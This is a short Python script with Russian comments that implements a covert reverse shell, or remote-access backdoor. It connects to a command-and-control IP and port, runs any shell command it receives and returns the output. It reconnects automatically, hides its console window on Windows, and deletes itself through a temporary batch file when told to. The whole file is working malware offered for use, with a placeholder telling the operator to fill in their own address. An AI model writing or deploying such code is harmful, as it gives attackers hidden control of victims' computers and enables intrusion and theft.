import socket
import subprocess
import os
import sys
import shutil

# Замени на свой IP (внешний или локальный)
C2_IP = "127.0.0.1" 
C2_PORT = 4444

def connect():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((C2_IP, C2_PORT))
            
            while True:
                data = s.recv(1024).decode('utf-8')
                if not data:
                    break
                
                # Спец-команды для самоудаления
                if data.strip() == "uninstall":
                    # Скрипт самоудаления
                    bat_path = os.path.join(os.environ['TEMP'], "cleanup.bat")
                    with open(bat_path, "w") as bat:
                        bat.write(f"@echo off\nping 127.0.0.1 -n 3 > nul\ndel /f /q {sys.executable}\ndel %~f0")
                    subprocess.Popen(bat_path, shell=True)
                    sys.exit()

                # Выполнение обычной команды
                try:
                    output = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=10)
                    s.send(output)
                except subprocess.TimeoutExpired:
                    s.send(b"[!] Command timeout.")
                except Exception as e:
                    s.send(str(e).encode('utf-8'))
                    
        except Exception:
            import time
            time.sleep(5) # Ждем и переподключаемся, если связь упала

if __name__ == "__main__":
    # Прячем консоль (только для Windows)
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    connect()
